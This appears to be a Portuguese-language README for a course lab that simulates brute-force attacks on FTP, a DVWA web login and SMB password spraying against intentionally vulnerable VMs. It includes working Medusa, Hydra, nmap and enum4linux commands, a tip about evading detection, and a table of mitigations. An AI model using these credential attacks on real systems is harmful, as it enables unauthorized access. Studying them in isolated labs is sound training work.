# 🔐 Ataques de Força Bruta com Kali Linux e Medusa — Laboratório Controlado

Projeto desenvolvido como parte do desafio de projeto **"Explorando Ataques de Força Bruta com Kali Linux e Medusa"** da [Digital Innovation One (DIO)](https://www.dio.me/).

> ⚠️ **Aviso legal e ético:** todos os testes aqui documentados foram realizados **exclusivamente em um laboratório isolado**, em uma rede *host-only* sem acesso à internet, contra máquinas virtuais **intencionalmente vulneráveis** (Metasploitable 2 e DVWA), criadas para fins educacionais. **Nunca** execute essas técnicas contra sistemas, redes ou aplicações que não sejam de sua propriedade ou para os quais você não tenha autorização explícita por escrito. Testes de invasão não autorizados são crime (no Brasil, enquadrados principalmente na Lei 12.737/2012 e no Marco Civil da Internet).

---

## 📌 Objetivo

Simular, em ambiente controlado, três cenários clássicos de ataque de credenciais:

1. **Força bruta em FTP** (Metasploitable 2) com Medusa;
2. **Automação de tentativas em formulário web** (DVWA — login);
3. **Password spraying em SMB** com enumeração prévia de usuários.

E, a partir disso, documentar o processo técnico, os resultados e as medidas de mitigação correspondentes — reforçando os conceitos vistos nas aulas sobre segurança ofensiva, auditoria de senhas e boas práticas defensivas.

---

## 🧪 Ambiente de Laboratório

| Componente | Função | Observações |
|---|---|---|
| **Kali Linux** | Máquina atacante | VM com Medusa, Nmap, Hydra, enum4linux instalados por padrão |
| **Metasploitable 2** | Alvo vulnerável | Expõe FTP (vsftpd 2.3.4), SMB (Samba) e outros serviços propositalmente mal configurados |
| **DVWA** (Damn Vulnerable Web Application) | Alvo web vulnerável | Rodando sobre o próprio Metasploitable 2 ou em uma VM/container separado com Apache + MySQL + PHP |
| **VirtualBox** | Hipervisor | Rede configurada como **Host-Only Adapter** |

### Topologia de rede

```
[ Kali Linux ]  <----->  [ Rede Host-Only VirtualBox ]  <----->  [ Metasploitable 2 + DVWA ]
  192.168.56.101                192.168.56.0/24                     192.168.56.102
```

### Por que rede Host-Only?

Isola completamente o laboratório da internet e da rede local do host, evitando:
- Vazamento acidental de tráfego de ataque para fora do ambiente de testes;
- Qualquer chance de o Metasploitable (que é propositalmente cheio de falhas) ser exposto/comprometido por terceiros;
- Conflitos de IP com a rede doméstica/corporativa.

Configuração resumida no VirtualBox: `Arquivo > Gerenciador de Redes Host-only > Criar` e, em cada VM, `Configurações > Rede > Adaptador 1 > Host-only Adapter`.

---

## 🗂️ Estrutura do Repositório

```
dio-bruteforce-challenge/
├── README.md                     <- este arquivo
├── wordlists/
│   ├── usuarios.txt               <- usuários de teste comuns
│   ├── senhas.txt                 <- senhas fracas para brute force
│   └── senhas_spray.txt           <- poucas senhas, usadas no password spraying
├── scripts/
│   ├── 01_recon_nmap.sh           <- reconhecimento de portas/serviços
│   ├── 02_medusa_ftp.sh           <- brute force FTP com Medusa
│   ├── 03_medusa_smb_spray.sh     <- enumeração + password spraying SMB
│   └── 04_hydra_dvwa_login.sh     <- automação do login web do DVWA
└── images/                        <- capturas de tela das execuções (prints)
```

---

## 1️⃣ Etapa 1 — Reconhecimento

Antes de qualquer ataque de credenciais, é preciso identificar quais serviços o alvo expõe.

```bash
nmap -sn 192.168.56.0/24          # descobre hosts ativos na rede
nmap -sV -sC -p- 192.168.56.102   # varredura completa de portas e versões
```

Serviços relevantes encontrados no Metasploitable 2 (saída típica):

```
21/tcp   open  ftp     vsftpd 2.3.4
22/tcp   open  ssh     OpenSSH 4.7p1
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
80/tcp   open  http    Apache httpd 2.2.8
```

📷 *Print sugerido: `images/01-nmap-scan.png`*

---

## 2️⃣ Etapa 2 — Força Bruta em FTP com Medusa

O FTP do Metasploitable 2 (vsftpd 2.3.4) aceita autenticação por usuário/senha e é um alvo clássico para brute force.

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f
```

**Parâmetros principais do Medusa:**

| Flag | Significado |
|---|---|
| `-h` | host alvo |
| `-U` | arquivo de wordlist de usuários |
| `-P` | arquivo de wordlist de senhas |
| `-M` | módulo de serviço (`ftp`, `ssh`, `smbnt`, `http`, etc.) |
| `-t` | número de threads (tentativas em paralelo) |
| `-f` | para a execução assim que encontrar a primeira credencial válida |
| `-O` | salva o log de saída em arquivo |

**Resultado esperado:** o usuário `msfadmin` com senha `msfadmin` é uma credencial propositalmente fraca no Metasploitable 2, usada aqui para validar que o ataque funciona.

📷 *Print sugerido: `images/02-medusa-ftp-sucesso.png`*

---

## 3️⃣ Etapa 3 — Automação de Login no DVWA (Web)

Diferente do FTP, formulários web costumam ter tokens CSRF, cookies de sessão e mensagens de erro específicas, então o ataque precisa ser adaptado.

### Passo a passo

1. Configurar o DVWA com nível de segurança **"low"** (`DVWA Security` no menu), já que níveis mais altos adicionam proteções (CAPTCHA, tokens reforçados) propositalmente para ensinar mitigação;
2. Identificar o nome dos campos do formulário (via "Inspecionar elemento" no navegador): `username`, `password`, `Login`;
3. Identificar uma string que aparece **apenas quando o login falha** (ex.: `"Login failed"`), usada pela ferramenta para diferenciar tentativa certa de errada;
4. Executar o ataque:

```bash
hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

> **Por que Hydra e não só Medusa nesta etapa?** O Medusa também possui módulo `http`, mas o tratamento de formulários com token CSRF dinâmico (comum em logins web modernos) é mais direto no Hydra com o módulo `http-post-form`. Essa troca de ferramenta foi uma decisão documentada de adaptação ao cenário — o conceito de automação de tentativas (brute force) é o mesmo.

📷 *Print sugerido: `images/03-dvwa-login-bruteforce.png`*

---

## 4️⃣ Etapa 4 — Password Spraying em SMB com Enumeração de Usuários

Ao contrário do brute force tradicional (muitas senhas por usuário), o **password spraying** testa **poucas senhas contra muitos usuários**, reduzindo a chance de bloqueio de conta por excesso de tentativas.

### 4.1 Enumeração de usuários

```bash
enum4linux -U 192.168.56.102
# ou
smbclient -L //192.168.56.102/ -N
```

Isso lista contas válidas do Samba configurado no Metasploitable 2, que alimentam a wordlist `usuarios.txt`.

### 4.2 Spray de senhas

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas_spray.txt \
       -M smbnt \
       -t 2
```

Note o uso de **poucas senhas** (`senhas_spray.txt`) e **threads reduzidas** (`-t 2`), simulando um spray mais realista e "silencioso" — no mundo real, o atacante também espaçaria as tentativas no tempo para evitar detecção por SIEM/IDS.

📷 *Print sugerido: `images/04-smb-spray.png`*

---

## 🛡️ Validação de Acessos

Após cada ataque bem-sucedido, a credencial encontrada foi validada manualmente:

```bash
ftp 192.168.56.102                 # testando login FTP manual
smbclient //192.168.56.102/tmp -U usuario  # testando acesso SMB
```

Isso confirma que o "sucesso" reportado pela ferramenta automatizada corresponde a um acesso real, evitando falsos positivos.

---

## 🧯 Recomendações de Mitigação

| Vetor | Risco identificado | Mitigação recomendada |
|---|---|---|
| **FTP** | Credenciais fracas, serviço vsftpd desatualizado, sem bloqueio de tentativas | Desativar FTP anônimo/legado, usar SFTP/FTPS, impor política de senha forte, `fail2ban` para bloquear IPs após N tentativas |
| **Login Web (DVWA)** | Sem limite de tentativas, sem CAPTCHA, sem MFA | Implementar *rate limiting*, CAPTCHA após X tentativas, bloqueio temporário de conta, autenticação multifator (MFA) |
| **SMB** | Contas de usuário enumeráveis, senhas previsíveis, sem política de lockout | Desativar enumeração anônima (RestrictAnonymous), política de lockout de conta, senhas complexas, monitorar múltiplos logins falhos entre contas (padrão de spraying) |
| **Geral** | Falta de monitoramento | Centralizar logs (SIEM), alertas para múltiplas falhas de autenticação, autenticação multifator em todos os serviços críticos, segmentação de rede |

---

## 📚 Conceitos Estudados

- **Força bruta (Brute Force):** testar sistematicamente combinações de usuário/senha até encontrar uma válida.
- **Password Spraying:** variação do brute force que testa poucas senhas comuns contra muitas contas, evitando lockout por tentativas excessivas em uma única conta.
- **Enumeração de usuários:** descobrir contas válidas antes do ataque de senha, aumentando a eficiência do spray/brute force.
- **Rede Host-Only:** isolamento de rede virtual usado para laboratórios de segurança, evitando exposição acidental de máquinas vulneráveis.
- **Diferença entre ferramentas (Medusa x Hydra):** ambas realizam ataques de autenticação em múltiplos protocolos, mas cada uma tem pontos fortes em módulos específicos — na prática, o pentester escolhe a ferramenta mais adequada ao protocolo/cenário.

---

## 🎥 Vídeo-aulas Assistidas

- [x] Introdução a ataques de força bruta
- [x] Configuração do ambiente (Kali Linux + Metasploitable 2 no VirtualBox)
- [x] Uso do Medusa para FTP
- [x] Automação de ataques em formulários web (DVWA)
- [x] Password spraying em SMB

---

## 🧰 Ferramentas Utilizadas

- [Kali Linux](https://www.kali.org)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [Nmap](https://nmap.org/book/)
- [enum4linux](https://github.com/CiscoCXSecurity/enum4linux)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [DVWA](http://www.dvwa.co.uk/)

---

## ✅ Conclusão

Este laboratório reforçou, na prática, como credenciais fracas e a ausência de controles básicos (rate limiting, MFA, lockout de contas) tornam serviços expostos extremamente vulneráveis a ataques automatizados simples. Mais importante que executar o ataque foi entender **por que** ele funciona e **como mitigá-lo** — o que torna este exercício tão relevante para quem atua (ou quer atuar) com segurança ofensiva e defensiva.

---

### 👤 Autor

Projeto desenvolvido como parte do desafio da [Digital Innovation One (DIO)](https://www.dio.me/).
# dio-bruteforce-challenge
